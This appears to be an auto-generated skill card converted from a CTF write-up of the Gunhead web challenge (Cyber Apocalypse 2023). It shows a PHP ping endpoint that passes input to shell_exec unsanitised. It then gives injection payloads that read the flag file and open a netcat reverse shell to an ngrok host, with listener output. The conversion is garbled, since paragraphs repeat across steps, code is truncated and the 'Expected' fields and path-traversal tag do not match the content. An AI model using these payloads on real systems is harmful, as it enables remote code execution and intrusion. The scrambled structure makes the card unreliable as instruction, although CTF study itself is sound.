---
id: challenge-gunhead-a46177
name: Gunhead
description: Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [gunhead, path_traversal, cyber apocalypse 2023]
tools: [burpsuite, netcat, file, docker]
artifacts: [.txt, .zip, .conf, .png]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-af65508ca827
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Gunhead

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-af65508ca827.json` (`TECH-E1023018E073BE0E`)
**Source validation:** `imported`

## When to use

- Gunhead
- path_traversal
- Cyber Apocalypse 2023

## Steps

### 1. Enumeration

Home page: In this challenge, we can download a file: But before we look into the source code, let's play with the application. Status: This will show the status of the "Integer". Needs: Show what the "Integer" needs. Commands:* Oh! Looks like we can run some commands? Let's type /help: Cool! We can /clear the command prompt, /ping [device IP] to check recon system, /storage to check storage. Hmm... I can smell some OS command injection! Let's look at the source code! The web application's struc

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:08:57(HKT)]
└> file web_gunhead.zip
web_gunhead.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:08:59(HKT)]
└> unzip web_gunhead.zip
Archive:  web_gunhead.zip
   creating: web_gunhead/
   creating: web_gunhead/config/
  inflating: web_gunhead/config/fpm.conf
  inflating: web_gunhead/config/supervisord.conf
  inflating: web_gunhead/config/nginx.conf
  inflating: web_gunhead/Dockerfile
  inflating: web_gunhead/build-docker.sh
 extracting: web_gunhead/flag.txt
   creating: web_gunhead/challenge/
  inflating: web_gunhead/challenge/index.php
   creating: web_gunhead/challenge/models/
  inflating: web_gunhead/challenge/models/ReconModel.php
   creating: web_gunhead/challenge/static/
   creating: web_gunhead/challenge/static/css/
  inflating: web_gunhead/challenge/static/css/style.css
   creating: web_gunhead/challenge/static/images/
  inflating: web_gunhead/challenge/static/images/terminal.png
  inflating: web_gunhead/challenge/static/images/face.png
 extracting: web_gunhead/challenge/static/images/needs.png
  inflating: web_gunhead/challenge/static/images/back.png
  inflating: web_gunhead/challenge/static/images/figure.png
   creating: web_gunhead/challenge/static/js/
  inflating: web_gunhead/challenge/static/js/script.js
  inflating: web_gunhead/challenge/static/js/jquery.js
   creating: web_gunhead/challenge/static/fonts/
 extracting: web_gunhead/challenge/static/fonts/vt323.woff2
  inflating: web_gunhead/challenge/static/fonts/intfallplus.ttf
  inflating: web_gunhead/challenge/static/fonts/orbitron.woff
  inflating: web_gunhead/challenge/Router.php
   creating: web_gunhead/challenge/controllers/
  inflating: web_gunhead/challenge/controllers/ReconController.php
   creating: web_gunhead/challenge/views/
  inflating: web_gunhead/challenge/views/index.php
```

**Expected:** show the status of the "Integer".

### 2. Enumeration (command 2)

Home page: In this challenge, we can download a file: But before we look into the source code, let's play with the application. Status: This will show the status of the "Integer". Needs: Show what the "Integer" needs. Commands:* Oh! Looks like we can run some commands? Let's type /help: Cool! We can /clear the command prompt, /ping [device IP] to check recon system, /storage to check storage. Hmm... I can smell some OS command injection! Let's look at the source code! The web application's struc

```bash
view('index');
    }

    public function ping($router)
    {
        $jsonBody = json_decode(file_get_contents('php://input'), true);

        if (empty($jsonBody) || !array_key_exists('ip', $jsonBody))
        {
            return $router->jsonify(['message' => 'Insufficient parameters!']);
        }

        $pingResult = new ReconModel($jsonBody['ip']);

        return $router->jsonify(['output' => $pingResult->getOutput()]);
    }
}
```

**Expected:** show the status of the "Integer".

### 3. Enumeration (command 3)

Home page: In this challenge, we can download a file: But before we look into the source code, let's play with the application. Status: This will show the status of the "Integer". Needs: Show what the "Integer" needs. Commands:* Oh! Looks like we can run some commands? Let's type /help: Cool! We can /clear the command prompt, /ping [device IP] to check recon system, /storage to check storage. Hmm... I can smell some OS command injection! Let's look at the source code! The web application's struc

```bash
ip = $ip;
    }

    public function getOutput()
    {
        # Do I need to sanitize user input before passing it to shell_exec?
        return shell_exec('ping -c 3 '.$this->ip);
    }
}
```

**Expected:** show the status of the "Integer".

### 4. Exploitation

Now, let's try to ping 127.0.0.1, or localhost: Burp Suite HTTP history: When we type that command, it'll send a POST request to /api/ping, with JSON body. If there's no error, it responses us a JSON data, which is the command's output. Armed with above information, we can send that request to Burp Suite's Repeater, and inject some commands!! After some testing the || works! Nice! Now we can confirm there's a RCE vulnerability via the shell_exec! Let's read the flag! Or, you can get a shell :D P Documented artifact: { "ip":" || cat ../flag.txt" }

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:43(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:17969 -> localhost:4444 [...] ... ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:09(HKT)] └> nc -lnvp 4444 listening on [any] 4444 ... connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 56612 whoami;hostname;id;ip a www ng-gunhead-axuru-69c8bcb87c-nsl6z uid=1000(www) gid=1000(www) groups=1000(www) 1: lo: mtu 65536 qdisc noqueu

### 5. Exploitation (command 2)

Now, let's try to ping 127.0.0.1, or localhost: Burp Suite HTTP history: When we type that command, it'll send a POST request to /api/ping, with JSON body. If there's no error, it responses us a JSON data, which is the command's output. Armed with above information, we can send that request to Burp Suite's Repeater, and inject some commands!! After some testing the || works! Nice! Now we can confirm there's a RCE vulnerability via the shell_exec! Let's read the flag! Or, you can get a shell :D P

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:09(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:43(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:17969 -> localhost:4444 [...] ... ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:09(HKT)] └> nc -lnvp 4444 listening on [any] 4444 ... connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 56612 whoami;hostname;id;ip a www ng-gunhead-axuru-69c8bcb87c-nsl6z uid=1000(www) gid=1000(www) groups=1000(www) 1: lo: mtu 65536 qdisc noqueu

### 6. Exploitation (command 3)

Now, let's try to ping 127.0.0.1, or localhost: Burp Suite HTTP history: When we type that command, it'll send a POST request to /api/ping, with JSON body. If there's no error, it responses us a JSON data, which is the command's output. Armed with above information, we can send that request to Burp Suite's Repeater, and inject some commands!! After some testing the || works! Nice! Now we can confirm there's a RCE vulnerability via the shell_exec! Let's read the flag! Or, you can get a shell :D P Documented artifact: { "ip":" || nc 0.tcp.ap.ngrok.io 17969 -e '/bin/sh'" }

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:43(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:17969 -> localhost:4444 [...] ... ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Gunhead)-[2023.03.18|21:28:09(HKT)] └> nc -lnvp 4444 listening on [any] 4444 ... connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 56612 whoami;hostname;id;ip a www ng-gunhead-axuru-69c8bcb87c-nsl6z uid=1000(www) gid=1000(www) groups=1000(www) 1: lo: mtu 65536 qdisc noqueu

## Placeholders to review

`HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
